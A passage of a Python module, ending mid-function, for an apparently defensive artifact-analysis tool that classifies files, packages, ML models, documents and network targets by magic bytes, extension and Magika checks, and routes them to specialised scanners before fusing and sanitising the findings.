"""Unified zero-config universal artifact router (`rewb.universal_deep.v1`).

Automatically classifies any file or directory target via Magika content
verification + magic bytes + extension, routes to the specialized deep
analysis stack, runs cross-branch convergent kill-chain fusion, computes
authoritative verdict + counterfactual `evasion_k` explanation, and
optionally emits an Ed25519-signed deep verdict pack.

Basename-only evidence (zero PII / zero full filesystem paths in output).
"""

from __future__ import annotations

import argparse
import io
import json
import logging
import math
import os
import re
import shutil
import struct
import sys
import tempfile
import time
import urllib.parse
import zipfile
from pathlib import Path
from typing import Any

import models
import verdict

SCHEMA_VERSION = "rewb.universal_deep.v1"

_OPTIONAL_EXTERNAL_TOOLS: tuple[str, ...] = (
    "rg",
    "fd",
    "gitleaks",
    "trivy",
    "syft",
    "httpx",
    "nuclei",
    "subfinder",
    "dnsx",
    "tlsx",
    "katana",
    "opengrep",
)
_SETUP_HINT = "Run 'tool-graph setup-tools' to install external engines"

_OCI_EXTS = frozenset({".tar", ".tgz", ".tar.gz"})
_PACKAGE_EXTS = frozenset({
    ".whl", ".nupkg", ".vsix", ".crx", ".jar", ".war", ".ear", ".gem", ".crate",
})
_DOCUMENT_EXTS = frozenset({
    ".pdf", ".docx", ".docm", ".xlsx", ".xlsm", ".pptx", ".pptm",
    ".doc", ".xls", ".ppt", ".dot", ".xlt", ".pot", ".rtf", ".msg",
})
_ML_MODEL_EXTS = frozenset({
    ".pkl", ".pickle", ".pt", ".pth", ".ckpt", ".safetensors", ".gguf",
    ".onnx", ".h5", ".hdf5", ".keras", ".joblib", ".tflite",
})
_EVM_EXTS = frozenset({".sol", ".vy", ".evm"})
_EMAIL_EXTS = frozenset({".eml", ".mht", ".mhtml"})
_CONTAINER_EXTS = frozenset({".asar", ".ipa", ".deb", ".iso"})
_COMPRESSED_TAR_EXTS = frozenset({
    ".tar.xz", ".txz", ".tbz", ".tbz2", ".tar.bz2", ".tar.zst", ".tzst",
    ".tar.lzma", ".tlz",
})
_FIRMWARE_EXTS = frozenset({".bin", ".img", ".rom", ".fw", ".squashfs"})
_NATIVE_EXTS = frozenset({".exe", ".dll", ".so", ".sys", ".dylib", ".elf"})
_SOURCE_EXTS = frozenset({
    ".py", ".pyw", ".js", ".mjs", ".cjs", ".ts", ".jsx", ".tsx", ".go", ".rs", ".java",
    ".c", ".cpp", ".cxx", ".cc", ".h", ".hh", ".hxx", ".hpp", ".lua", ".rb", ".php",
    ".php3", ".php4", ".php5", ".phtml", ".pl", ".pm", ".rake", ".gemspec", ".sh",
    ".bash", ".zsh", ".ksh", ".vbs", ".vbe", ".wsf", ".wsh", ".hta", ".jse",
    ".ps1", ".psm1", ".psd1", ".bat", ".cmd", ".html", ".htm",
    ".yaml", ".yml", ".json", ".toml", ".env", ".tf",
    ".sql", ".xml", ".txt", ".md",
})
_SCRIPT_AUDIT_EXTS = frozenset({
    ".py", ".pyw", ".js", ".mjs", ".cjs", ".ts",
    ".ps1", ".psm1", ".psd1", ".bat", ".cmd", ".sh", ".bash", ".zsh", ".ksh",
    ".lua", ".go", ".rs", ".c", ".cpp", ".cxx", ".cc", ".h", ".hh", ".hxx", ".hpp",
    ".html", ".htm", ".vbs", ".vbe", ".wsf", ".wsh", ".hta", ".jse",
    ".php", ".php3", ".php4", ".php5", ".phtml", ".rb", ".rake", ".gemspec", ".pl", ".pm",
})
_CFB_MAGIC = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1"
_COMPRESSED_MAGICS = (
    (b"\x1f\x8b", "gzip"),
    (b"BZh", "bzip2"),
    (b"\xfd7zXZ\x00", "xz"),
    (b"\x28\xb5\x2f\xfd", "zstd"),
)
_ZIP_MAGICS = (b"PK\x03\x04", b"PK\x05\x06", b"PK\x07\x08")
_HDF5_MAGIC = b"\x89HDF\r\n\x1a\n"
_ZIP_PACKAGE_MARKERS = (
    ".dist-info/", "pkg-info", "setup.py", ".nuspec", "extension.vsixmanifest",
    "meta-inf/manifest.mf", "package/package.json", "composer.json", "go.mod",
)
_TAR_PACKAGE_MARKERS = (
    "pkg-info", "setup.py", "composer.json", "go.mod", "cargo.toml",
    "package/package.json", "metadata.gz",
)

_SQUASHFS_MAGICS = (b"hsqs", b"sqsh", b"qshs", b"shsq")
_UBOOT_MAGIC = b"\x27\x05\x19\x56"
_MACHO_MAGICS = (
    b"\xfe\xed\xfa\xce",
    b"\xfe\xed\xfa\xcf",
    b"\xce\xfa\xed\xfe",
    b"\xcf\xfa\xed\xfe",
    b"\xca\xfe\xba\xbe",
)

_DEEP_ROUTE_PACKS: dict[str, dict[str, Any]] = {}


def register_deep_route(
    family: str,
    *,
    magic: tuple[bytes, ...] | list[bytes] = (),
    extensions: tuple[str, ...] | list[str] = (),
    detector: Any = None,
    handler: Any = None,
    scanner_name: str = "",
    skip_fixpoint_reentry: bool = False,
) -> None:
    """Register a Domain Pack deep-scan route without adding core `if/elif` branches."""
    fam = family.strip()
    if not fam:
        raise ValueError("deep route family must be non-empty")
    norm_exts = frozenset(
        e.lower() if e.startswith(".") else f".{e.lower()}"
        for e in extensions if str(e).strip()
    )
    norm_magic = tuple(bytes(m) for m in magic if m)
    _DEEP_ROUTE_PACKS[fam] = {
        "family": fam,
        "magic": norm_magic,
        "extensions": norm_exts,
        "detector": detector,
        "handler": handler,
        "scanner_name": scanner_name or fam,
        "skip_fixpoint_reentry": bool(skip_fixpoint_reentry),
    }


def unregister_deep_route(family: str) -> None:
    _DEEP_ROUTE_PACKS.pop(family.strip(), None)


def _sync_deep_routes() -> None:
    try:
        import plugin_loader as _uar_plugins

        if hasattr(_uar_plugins, "flush_deep_routes"):
            _uar_plugins.flush_deep_routes(register_deep_route)
    except (ImportError, AttributeError):
        pass


_SURFACE_ENRICHERS: dict[str, tuple[frozenset[str], Any]] = {}


def register_surface_enricher(name: str, families: tuple[str, ...] | set[str] | frozenset[str], fn: Any) -> None:
    """Register a non-hijacking parallel enricher for existing route families (apk, source_code, workspace, etc.)."""
    key = name.strip()
    if not key or not callable(fn):
        raise ValueError(f"invalid surface enricher {name!r}")
    _SURFACE_ENRICHERS[key] = (frozenset(str(f).strip() for f in families if str(f).strip()), fn)


def unregister_surface_enricher(name: str) -> None:
    _SURFACE_ENRICHERS.pop(name.strip(), None)


def _run_surface_enrichers(
    target: Path,
    route_family: str,
    all_findings: list[dict[str, Any]],
    scanners_invoked: list[str],
    telemetry: list[dict[str, Any]],
) -> dict[str, Any] | None:
    surface_entities: dict[str, Any] | None = None
    for en_name, (en_fams, en_fn) in list(_SURFACE_ENRICHERS.items()):
        if en_fams and route_family not in en_fams and "*" not in en_fams:
            continue
        t_en = time.perf_counter()
        try:
            en_res = en_fn(target, route_family)
            en_findings = [
                fd
                for item in ((en_res.get("findings") or []) if isinstance(en_res, dict) else [])
                if (fd := _finding_to_dict(item, target, doc_authority="enrichment")) is not None
            ]
            all_findings.extend(en_findings)
            if isinstance(en_res, dict) and isinstance(en_res.get("surface_entities"), dict):
                surface_entities = en_res["surface_entities"]
            scanners_invoked.append(en_name)
            telemetry.append({
                "branch": en_name,
                "status": "ok",
                "elapsed_ms": round((time.perf_counter() - t_en) * 1000.0, 3),
                "finding_count": len(en_findings),
            })
        except Exception as exc:  # noqa: BLE001
            telemetry.append({
                "branch": en_name,
                "status": "skipped",
                "elapsed_ms": round((time.perf_counter() - t_en) * 1000.0, 3),
                "finding_count": 0,
                "reason": str(exc)[:160],
            })
    return surface_entities


def _match_deep_route_magic(head: bytes) -> tuple[str, str] | None:
    best_fam: str | None = None
    best_len = 0
    for fam, spec in _DEEP_ROUTE_PACKS.items():
        for pat in spec["magic"]:
            if len(pat) > best_len and head.startswith(pat):
                best_fam = fam
                best_len = len(pat)
    return (best_fam, best_fam) if best_fam is not None else None


def _match_deep_route_fallback(target: Path, head: bytes, ext: str) -> tuple[str, str] | None:
    for fam, spec in _DEEP_ROUTE_PACKS.items():
        det = spec.get("detector")
        if callable(det):
            tag = det(target, head)
            if tag:
                return fam, str(tag)
        if ext and ext in spec["extensions"]:
            return fam, fam
    return None


def _read_magic_header(path: Path, max_bytes: int = 1024) -> bytes:
    try:
        with path.open("rb") as fh:
            return fh.read(max_bytes)
    except OSError:
        return b""


def _looks_like_asar(head: bytes, file_size: int) -> bool:
    """Content-first Electron ASAR sniff: Chromium Pickle header + JSON file table."""
    if len(head) < 16:
        return False
    try:
        pickle_size, header_size, _hdr_obj_size, json_len = struct.unpack("<IIII", head[:16])
    except struct.error:
        return False
    if pickle_size != 4 or header_size < 4 or json_len == 0 or 16 + json_len > file_size:
        return False
    return b'"files"' in head[16 : min(16 + json_len, len(head))]


def _compressed_stream_is_tar(target: Path, head: bytes) -> bool:
    """Sniff compressed tar streams (.gz/.xz/.bz2/.zst) without full decompression."""
    try:
        import primitive_recursive_unpacker

        return bool(primitive_recursive_unpacker._compressed_stream_is_tar(head))
    except Exception:  # noqa: BLE001 -- fail closed to magic-only routing
        return False


def _zip_looks_like_package(target: Path) -> bool:
    """Bounded name sniff for ZIP-based package ecosystems (sdist/npm/composer/etc.)."""
    try:
        import zipfile

        with zipfile.ZipFile(target, "r") as zf:
            names = [n.replace("\\", "/").lower() for n in zf.namelist()[:256]]
    except Exception:  # noqa: BLE001 -- corrupt/non-zip falls through
        return False
    for n in names:
        base = n.rsplit("/", 1)[-1]
        if any(m in n for m in (".dist-info/",)) or base in _ZIP_PACKAGE_MARKERS:
            return True
    return False


def _tar_looks_like_package(target: Path) -> bool:
    """Bounded member-name sniff for TAR/GZ package ecosystems (npm/sdist/gem/crate)."""
    try:
        import tarfile

        with tarfile.open(target, mode="r:*") as tf:
            names: list[str] = []
            for _count, member in enumerate(tf, start=1):
                if _count > 128:
                    break
                names.append(member.name.replace("\\", "/").lower())
    except Exception:  # noqa: BLE001 -- corrupt/non-tar falls through
        return False
    bases = {n.rsplit("/", 1)[-1] for n in names}
    if any(".dist-info/" in n for n in names):
        return True
    if "metadata.gz" in bases and "data.tar.gz" in bases:
        return True
    if any(n.endswith("build.rs") for n in names):
        return True
    if any(n == "package.json" or n.endswith("/package.json") for n in names):
        return True
    return any(b in _TAR_PACKAGE_MARKERS for b in bases)


def _sanitize_str(raw: str, target: Path) -> str:
    if not raw:
        return ""
    base = target.name or "artifact"
    parent_str = str(target.parent)
    candidates = {
        str(target),
        str(target).replace("\\", "/"),
        parent_str,
        parent_str.replace("\\", "/"),
    }
    try:
        resolved = target.resolve()
        candidates.add(str(resolved))
        candidates.add(str(resolved).replace("\\", "/"))
        candidates.add(str(resolved.parent))
        candidates.add(str(resolved.parent).replace("\\", "/"))
    except OSError:
        pass
    out = raw
    for cand in sorted((c for c in candidates if len(c) > 2), key=len, reverse=True):
        if cand in out:
            replacement = base if cand.endswith(base) else ""
            out = out.replace(cand, replacement)
    out = models._sanitize_host_paths(out, [False])
    return out.lstrip("/\\") or base


def _sanitize_evidence(value: Any, target: Path) -> dict[str, Any]:
    """Recursively sanitize evidence to basename-only strings and return a dict."""
    def _clean(obj: Any) -> Any:
        if isinstance(obj, str):
            return _sanitize_str(obj, target)
        if isinstance(obj, dict):
            return {str(k): _clean(v) for k, v in obj.items()}
        if isinstance(obj, (list, tuple)):
            return [_clean(v) for v in obj]
        return obj

    if isinstance(value, dict):
        return _clean(value)
    if value is None or value == "":
        return {}
    return {"detail": _clean(value)}


def _finding_to_dict(item: Any, target: Path, doc_authority: str = "primary") -> dict[str, Any] | None:
    if isinstance(item, models.Finding):
        raw_tool = str(getattr(item, "tool", None) or "unknown")
        raw_auth = str(getattr(item, "authority", None) or doc_authority or "primary")
        norm = models.normalize_finding(item, raw_tool, strict_internal=False)
        dumped = norm.model_dump()
        out: dict[str, Any] = {
            "tool": raw_tool,
            "rule": dumped["rule"],
            "severity": dumped["severity"],
            "category": models.finding_category(dumped["rule"]),
            "message": _sanitize_str(str(dumped.get("message") or ""), target) if dumped.get("message") else "",
            "evidence": _sanitize_evidence(dumped.get("evidence"), target),
            "authority": raw_auth,
        }
        if dumped.get("mitre"):
            out["mitre"] = list(dumped["mitre"]) if isinstance(dumped["mitre"], list) else [str(dumped["mitre"])]
        if dumped.get("swc"):
            out["swc"] = str(dumped["swc"])
        return out
    if isinstance(item, dict):
        if not (item.get("rule") or item.get("rule_id") or item.get("id") or item.get("check_id")):
            return None
        payload = dict(item)
        if not payload.get("message"):
            fallback_msg = payload.get("title") or payload.get("summary") or payload.get("detail") or ""
            if fallback_msg:
                payload["message"] = str(fallback_msg)
        raw_tool = str(payload.get("tool") or "unknown")
        norm = models.normalize_finding(payload, raw_tool, strict_internal=False)
        dumped = norm.model_dump()
        raw_msg = str(dumped.get("message") or "")
        out = {
            "tool": raw_tool,
            "rule": dumped["rule"],
            "severity": dumped["severity"],
            "category": models.finding_category(dumped["rule"]),
            "message": _sanitize_str(raw_msg, target) if raw_msg else "",
            "evidence": _sanitize_evidence(dumped.get("evidence"), target),
            "authority": str(payload.get("authority") or doc_authority or "primary"),
        }
        if dumped.get("mitre"):
            out["mitre"] = list(dumped["mitre"]) if isinstance(dumped["mitre"], list) else [str(dumped["mitre"])]
        if dumped.get("swc"):
            out["swc"] = str(dumped["swc"])
        return out
    return None


def _extract_findings_list(payload: Any, target: Path) -> list[dict[str, Any]]:
    # Branches such as script_auditor return Pydantic FindingsDoc/JsonDoc objects,
    # not dicts. Without model_dump() every finding from those branches was dropped.
    doc_authority = "primary"
    if hasattr(payload, "model_dump") and callable(payload.model_dump):
        try:
            doc_authority = str(getattr(payload, "authority", None) or "primary")
            payload = payload.model_dump()
            doc_authority = str(payload.get("authority") or doc_authority)
        except Exception:  # noqa: BLE001 -- fall through to the non-dict path
            pass
    raw_items: list[Any] = []
    if isinstance(payload, dict):
        doc_authority = str(payload.get("authority") or doc_authority or "primary")
        f = payload.get("findings")
        if isinstance(f, dict) and isinstance(f.get("items"), list):
            raw_items = f["items"]
        elif isinstance(f, list):
            raw_items = f
        elif isinstance(payload.get("items"), list):
            raw_items = payload["items"]
    elif isinstance(payload, list):
        raw_items = payload
    out: list[dict[str, Any]] = []
    for item in raw_items:
        norm = _finding_to_dict(item, target, doc_authority=doc_authority)
        if norm is not None:
            out.append(norm)
    return out


def _dedup_findings(items: list[dict[str, Any]]) -> list[dict[str, Any]]:
    seen: set[tuple[str, str, str, str]] = set()
    out: list[dict[str, Any]] = []
    for item in items:
        key = (
            str(item.get("tool", "")),
            str(item.get("rule", "")),
            str(item.get("severity", "")),
            json.dumps(item.get("evidence") or {}, sort_keys=True, default=str),
        )
        if key not in seen:
            seen.add(key)
            out.append(item)
    return out


def _run_magika_classify(target: Path) -> tuple[dict[str, Any], list[dict[str, Any]]]:
    try:
        import magika_content_verifier
    except Exception as exc:
        return {"available": False, "error": str(exc)}, []
    try:
        res = magika_content_verifier.verify_content_magika(target)
        findings = _extract_findings_list(res, target)
        meta = {
            "available": bool(res.get("available", True)),
            "label": str(res.get("magika_label") or res.get("label") or ""),
            "group": str(res.get("magika_group") or res.get("group") or ""),
            "magic_kind": str(res.get("magic_kind") or ""),
            "mismatch": bool(findings),
        }
        return meta, findings
    except Exception as exc:
        return {"available": False, "error": str(exc)}, []


def _classify_network_target(raw_target: str) -> str:
    """Classify a raw target string as url|domain|ipv4|ipv6|not_network without touching disk."""
    try:
        import ip_domain_recon_analyzer
    except Exception:
        return "not_network"
    try:
        return str(ip_domain_recon_analyzer.classify_network_target(raw_target))
    except Exception:
        return "not_network"


def _classify_ml_model_target(target: Path) -> str:
    """Classify PyTorch/Pickle/SafeTensors/GGUF/ONNX model artifacts without executing code."""
    try:
        import ml_model_supplychain_analyzer
    except Exception:
        return "not_ml_model"
    try:
        return str(ml_model_supplychain_analyzer.classify_ml_model_artifact(target))
    except Exception:
        return "not_ml_model"


def _classify_evm_target(target: Path) -> str:
    """Classify Solidity, Vyper, or EVM bytecode artifacts."""
    try:
        import smart_contract_evm_analyzer
    except Exception:
        return "not_evm"
    try:
        return str(smart_contract_evm_analyzer.classify_evm_artifact(target))
    except Exception:
        return "not_evm"


def _classify_email_target(target: Path) -> str:
    """Classify .eml/.mht/.mhtml email artifacts."""
    try:
        import email_phishing_forensics
    except Exception:
        return "not_email"
    try:
        return str(email_phishing_forensics.classify_email_artifact(target))
    except Exception:
        return "not_email"


def _classify_live_ref(raw_target: str) -> str:
    """Classify git/oci/purl live references without touching network."""
    try:
        import primitive_live_resolver
    except Exception:
        return "not_live_ref"
    try:
        return str(primitive_live_resolver.classify_live_ref(raw_target))
    except Exception:
        return "not_live_ref"


def _classify_container_target(target: Path, head: bytes) -> str:
    """Classify recursive containers (.asar/.ipa/.deb/.iso)."""
    try:
        import primitive_recursive_unpacker
    except Exception:
        return "not_container"
    try:
        return str(primitive_recursive_unpacker.classify_container(target, header=head))
    except Exception:
        return "not_container"


def _classify_forensic_target(target: Path, head: bytes) -> str:
    """Classify forensic binaries (SQLite, Windows registry hive, MDMP minidump)."""
    try:
        import primitive_forensic_binary
    except Exception:
        return "not_forensic"
    try:
        return str(primitive_forensic_binary.classify_forensic_binary(target, header=head))
    except Exception:
        return "not_forensic"


def _classify_declarative_target(target: Path) -> str:
    """Classify declarative TOML-driven text/markup/log formats."""
    try:
        import primitive_declarative_text
    except Exception:
        return "not_declarative"
    try:
        return str(primitive_declarative_text.classify_declarative_artifact(target))
    except Exception:
        return "not_declarative"


def _run_universal_unknown_blob_fallback(target: Path) -> dict[str, Any]:
    """Primitive 5: bounded entropy + embedded magic carver + IOC extractor for any unknown file."""
    max_read = 4 * 1024 * 1024
    try:
        with target.open("rb") as fh:
            data = fh.read(max_read)
    except OSError:
        data = b""

    size = len(data)
    entropy_bits = 0.0
    if size > 0:
        counts = [0] * 256
        for b in data:
            counts[b] += 1
        inv = 1.0 / size
        for c in counts:
            if c:
                p = c * inv
                entropy_bits -= p * math.log2(p)

    carved_magics: list[str] = []
    for label, sig in (
        ("pe", b"MZ"),
        ("elf", b"\x7fELF"),
        ("zip", b"PK\x03\x04"),
        ("pdf", b"%PDF-"),
        ("sqlite", b"SQLite format 3\x00"),
    ):
        if sig in data:
            carved_magics.append(label)

    urls = re.findall(rb"https?://[A-Za-z0-9._:/?&=%-]{6,120}", data)
    return {
        "size_bytes": size,
        "entropy_bits": round(entropy_bits, 4),
        "embedded_magics": carved_magics,
        "ioc_url_count": len(urls),
    }


def _classify_iac_target(target: Path) -> str:
    """Classify Dockerfile, Kubernetes YAML, Terraform, or GitHub Actions workflow files."""
    try:
        import iac_cicd_supplychain_analyzer
    except Exception:
        return "not_iac"
    try:
        return str(iac_cicd_supplychain_analyzer.classify_iac_artifact(target))
    except Exception:
        return "not_iac"


def _resolve_network_kind(raw_target: str) -> str:
    """Resolve network target kind; bare domains yield to existing local files/dirs."""
    net_kind = _classify_network_target(raw_target)
    if net_kind in {"url", "ipv4", "ipv6"}:
        return net_kind
    if net_kind == "domain":
        try:
            if Path(raw_target).exists():
                return "not_network"
        except OSError:
            pass
        return "domain"
    return "not_network"


def classify_artifact(target_path: str | Path) -> tuple[str, dict[str, Any], list[dict[str, Any]]]:
    """Classify a live ref, URL, domain, IP, file, or directory target into a deterministic routing family."""
    raw_target = str(target_path).strip()
    live_kind = _classify_live_ref(raw_target)
    if live_kind != "not_live_ref":
        return (
            "live_ref",
            {"target_kind": live_kind, "ext": "", "magic": live_kind, "magika": {"available": False}},
            [],
        )

    net_kind = _resolve_network_kind(raw_target)
    if net_kind == "url":
        return (
            "web_url",
            {"target_kind": "url", "ext": "", "magic": "url", "magika": {"available": False}},
            [],
        )
    if net_kind in {"domain", "ipv4", "ipv6"}:
        return (
            "network_target",
            {"target_kind": net_kind, "ext": "", "magic": net_kind, "magika": {"available": False}},
            [],
        )

    target = Path(target_path)
    if target.is_dir():
        return (
            "workspace",
            {"target_kind": "directory", "ext": "", "magic": "dir", "magika": {"available": False}},
            [],
        )

    name_lower = target.name.lower()
    ext = target.suffix.lower()
    try:
        file_size = target.stat().st_size
    except OSError:
        file_size = 0
    head = _read_magic_header(target, 65536)
    magika_meta, magika_findings = _run_magika_classify(target)
    magika_label = str(magika_meta.get("label") or "").lower()
    magika_group = str(magika_meta.get("group") or "").lower()

    is_pe = head.startswith(b"MZ") and (b"PE\x00\x00" in head or ext in _NATIVE_EXTS)
    is_elf = head.startswith(b"\x7fELF")
    is_macho = any(head.startswith(m) for m in _MACHO_MAGICS)
    is_wasm = head.startswith(b"\x00asm")
    is_gguf = head.startswith(b"GGUF")
    is_hdf5 = head.startswith(_HDF5_MAGIC)
    is_tflite = len(head) >= 8 and head[4:8] == b"TFL3"
    is_pickle_magic = len(head) >= 2 and head[0] == 0x80 and head[1] in (2, 3, 4, 5)
    is_zip_magic = head.startswith(_ZIP_MAGICS)
    is_tar_magic = len(head) >= 263 and head[257:262] == b"ustar"
    is_compressed = next(((m, k) for m, k in _COMPRESSED_MAGICS if head.startswith(m)), None)
    is_cfb_magic = head.startswith(_CFB_MAGIC)
    is_rtf_magic = head.lstrip()[:5].lower() == b"{\\rtf"
    is_iso_magic = len(head) >= 32774 and head[32768:32774] == b"\x01CD001"
    is_asar_magic = _looks_like_asar(head, file_size)
    is_firmware_magic = any(head.startswith(m) for m in _SQUASHFS_MAGICS) or head.startswith(_UBOOT_MAGIC)
    is_forensic_magic = (
        head.startswith(b"SQLite format 3\x00")
        or head.startswith(b"regf")
        or head.startswith(b"MDMP")
    )
    is_deb_magic = head.startswith(b"!<arch>\n")
    is_tar_gz_name = name_lower.endswith(".tar.gz")

    magic_tag = "unknown"
    route_family = "generic"
    _sync_deep_routes()
    pack_magic_hit = _match_deep_route_magic(head)

    # Stage 1: Strong binary/content magic FIRST (prevents extension-spoofing bypasses).
    if pack_magic_hit is not None:
        route_family, magic_tag = pack_magic_hit
    elif is_pe or is_elf or is_macho:
        route_family = "native_binary"
        magic_tag = "pe" if is_pe else ("elf" if is_elf else "macho")
    elif is_forensic_magic:
        f_kind = _classify_forensic_target(target, head)
        route_family = "forensic_binary"
        magic_tag = f_kind if f_kind != "not_forensic" else "forensic"
    elif is_cfb_magic:
        # Legacy OLE2 compound documents (.doc/.xls/.ppt/.msg/.msi-family docs).
        route_family = "document"
        magic_tag = "ole2"
    elif is_rtf_magic:
        route_family = "document"
        magic_tag = "rtf"
    elif is_iso_magic or ext == ".iso":
        c_kind = _classify_container_target(target, head)
        route_family = "recursive_container"
        magic_tag = c_kind if c_kind != "not_container" else "iso"
    elif is_asar_magic or ext == ".asar":
        route_family = "recursive_container"
        magic_tag = "asar"
    elif is_deb_magic:
        c_kind = _classify_container_target(target, head)
        route_family = "recursive_container"
        magic_tag = c_kind if c_kind != "not_container" else "deb"
    elif ext in _CONTAINER_EXTS:
        c_kind = _classify_container_target(target, head)
        route_family = "recursive_container"
        magic_tag = c_kind if c_kind != "not_container" else ext.lstrip(".") or "container"
    elif is_wasm:
        route_family = "wasm"
        magic_tag = "wasm"
    elif is_gguf:
        route_family = "ml_model"
        magic_tag = "gguf"
    elif is_hdf5:
        route_family = "ml_model"
        magic_tag = "keras_h5"
    elif is_tflite:
        route_family = "ml_model"
        magic_tag = "tflite"
    elif is_pickle_magic:
        route_family = "ml_model"
        magic_tag = "pickle"
    elif is_tar_magic:
        if ext in _PACKAGE_EXTS or _tar_looks_like_package(target):
            route_family = "package"
            magic_tag = "tar_package"
        else:
            route_family = "oci_container"
            magic_tag = "tar"
    elif is_compressed is not None:
        comp_kind = is_compressed[1]
        if _tar_looks_like_package(target):
            route_family = "package"
            magic_tag = "tar_package"
        elif is_tar_magic or _compressed_stream_is_tar(target, head):
            if ext in _OCI_EXTS or is_tar_gz_name or name_lower.endswith(".tgz"):
                route_family = "oci_container"
                magic_tag = "tar"
            else:
                route_family = "recursive_container"
                magic_tag = f"{comp_kind}_tar"
        else:
            route_family = "generic"
            magic_tag = comp_kind
    elif is_firmware_magic:
        route_family = "firmware"
        magic_tag = "firmware"
    elif is_zip_magic:
        if ext == ".apk" or magika_label == "apk":
            route_family = "apk"
            magic_tag = "apk_zip"
        elif ext == ".ipa":
            route_family = "recursive_container"
            magic_tag = "ipa"
        elif ext in _PACKAGE_EXTS:
            route_family = "package"
            magic_tag = "zip_package"
        elif ext in _DOCUMENT_EXTS:
            route_family = "document"
            magic_tag = "ooxml"
        elif ext in {".pt", ".pth", ".ckpt", ".pkl", ".pickle", ".joblib"}:
            route_family = "ml_model"
            magic_tag = "pytorch_zip"
        elif ext == ".keras":
            route_family = "ml_model"
            magic_tag = "keras_zip"
        elif ext in {".war", ".ear"} or _zip_looks_like_package(target):
            route_family = "package"
            magic_tag = "zip_package"
        else:
            route_family = "recursive_container"
            magic_tag = "zip"
    elif b"%PDF-" in head:
        route_family = "document"
        magic_tag = "pdf"
    # Stage 2: Extension / content-based classification (no conflicting binary magic).
    elif ext == ".apk" or magika_label == "apk":
        route_family = "apk"
        magic_tag = "apk_zip"
    elif ext in _PACKAGE_EXTS:
        # Non-ZIP package containers: .gem/.crate/.npm tgz are TAR streams; CRX has its own magic.
        route_family = "package"
        if head.startswith(b"Cr24") or ext == ".crx":
            magic_tag = "crx"
        elif ext in {".war", ".ear"}:
            magic_tag = "zip_package"
        else:
            magic_tag = "tar_package"
    elif ext in _COMPRESSED_TAR_EXTS or name_lower.endswith(tuple(_COMPRESSED_TAR_EXTS)):
        route_family = "recursive_container"
        magic_tag = "tar_compressed"
    elif ext in _OCI_EXTS or is_tar_gz_name or magika_label == "tar":
        if (is_tar_gz_name or ext == ".tgz") and _tar_looks_like_package(target):
            route_family = "package"
            magic_tag = "tar_package"
        else:
            route_family = "oci_container"
            magic_tag = "tar"
    elif ext == ".wasm" or magika_label == "wasm":
        route_family = "wasm"
        magic_tag = "wasm"
    elif ext in _DOCUMENT_EXTS or magika_label in {"pdf", "docx", "xlsx", "pptx", "rtf"}:
        route_family = "document"
        if ext == ".pdf" or magika_label == "pdf":
            magic_tag = "pdf"
        elif ext == ".rtf":
            magic_tag = "rtf"
        elif ext == ".msg" or ext in {".doc", ".xls", ".ppt", ".dot", ".xlt", ".pot"}:
            magic_tag = "ole2"
        else:
            magic_tag = "ooxml"
    elif ext == ".pth":
        # Non-ZIP / non-pickle .pth is an ASCII Python startup hook, not a PyTorch checkpoint.
        route_family = "source_code"
        magic_tag = "python_pth"
    elif ext in _ML_MODEL_EXTS:
        ml_kind = _classify_ml_model_target(target)
        route_family = "ml_model"
        magic_tag = ml_kind if ml_kind != "not_ml_model" else ext.lstrip(".") or "ml_model"
    elif ext in _EVM_EXTS:
        evm_kind = _classify_evm_target(target)
        route_family = "smart_contract_evm"
        magic_tag = evm_kind if evm_kind != "not_evm" else ext.lstrip(".") or "evm"
    elif ext in _EMAIL_EXTS or magika_label in {"eml", "mht", "mhtml"}:
        email_kind = _classify_email_target(target)
        route_family = "email_phishing"
        magic_tag = email_kind if email_kind != "not_email" else ext.lstrip(".") or "eml"
    elif ext in _FIRMWARE_EXTS:
        route_family = "firmware"
        magic_tag = "firmware"
    elif ext in _NATIVE_EXTS or magika_group == "executable":
        route_family = "native_binary"
        magic_tag = "executable"
    else:
        pack_fb_hit = _match_deep_route_fallback(target, head, ext)
        if pack_fb_hit is not None:
            route_family, magic_tag = pack_fb_hit
        else:
            iac_kind = _classify_iac_target(target)
            if iac_kind != "not_iac":
                route_family = "iac_cicd"
                magic_tag = iac_kind
            else:
                decl_kind = _classify_declarative_target(target)
                if decl_kind != "not_declarative":
                    route_family = "declarative_text"
                    magic_tag = decl_kind
                elif ext in _SOURCE_EXTS or magika_group in {"code", "text"}:
                    route_family = "source_code"
                    magic_tag = "source_text"

    meta = {
        "target_kind": "file",
        "ext": ext,
        "magic": magic_tag,
        "magika": magika_meta,
    }
    return route_family, meta, magika_findings


def _run_branch(
    branch_name: str,
    fn: Any,
    target: Path,
    telemetry: list[dict[str, Any]],
) -> tuple[dict[str, Any] | None, list[dict[str, Any]]]:
    t0 = time.perf_counter()
    try:
        res = fn()
        findings = _extract_findings_list(res, target)
        elapsed_ms = round((time.perf_counter() - t0) * 1000.0, 3)
        telemetry.append({
            "branch": branch_name,
            "status": "ok",
            "elapsed_ms": elapsed_ms,
            "finding_count": len(findings),
        })
        return (res if isinstance(res, dict) else None), findings
    except Exception as exc:
        elapsed_ms = round((time.perf_counter() - t0) * 1000.0, 3)
        telemetry.append({
            "branch": branch_name,
            "status": "skipped",
            "elapsed_ms": elapsed_ms,
            "finding_count": 0,
            "reason": str(exc)[:200],
        })
        return None, []


def _fuse_findings(findings: list[dict[str, Any]], target: Path, telemetry: list[dict[str, Any]]) -> list[dict[str, Any]]:
    t0 = time.perf_counter()
    try:
        import convergent_apk_fusion
    except Exception as exc:
        telemetry.append({
            "branch": "convergent_apk_fusion",
            "status": "skipped",
            "elapsed_ms": round((time.perf_counter() - t0) * 1000.0, 3),
            "finding_count": 0,
            "reason": str(exc)[:200],
        })
        return findings

    try:
        fused = convergent_apk_fusion.fuse_apk_branches(findings)
        existing_rules = {str(x.get("rule") or "") for x in findings}
        fused_items = [
            item
            for item in _extract_findings_list(fused, target)
            if str(item.get("rule") or "").startswith("killchain.")
            or str(item.get("rule") or "") not in existing_rules
        ]
        merged = _dedup_findings(findings + fused_items)
        telemetry.append({
            "branch": "convergent_apk_fusion",
            "status": "ok",
            "elapsed_ms": round((time.perf_counter() - t0) * 1000.0, 3),
            "finding_count": len(fused_items),
        })
        return merged
    except Exception as exc:
        telemetry.append({
            "branch": "convergent_apk_fusion",
            "status": "skipped",
            "elapsed_ms": round((time.perf_counter() - t0) * 1000.0, 3),
            "finding_count": 0,
            "reason": str(exc)[:200],
        })
        return findings


def _normalize_profile(profile: str) -> str:
    prof = (profile or "balanced").strip().lower()
    if prof not in models.POLICY_PROFILES:
        raise ValueError(
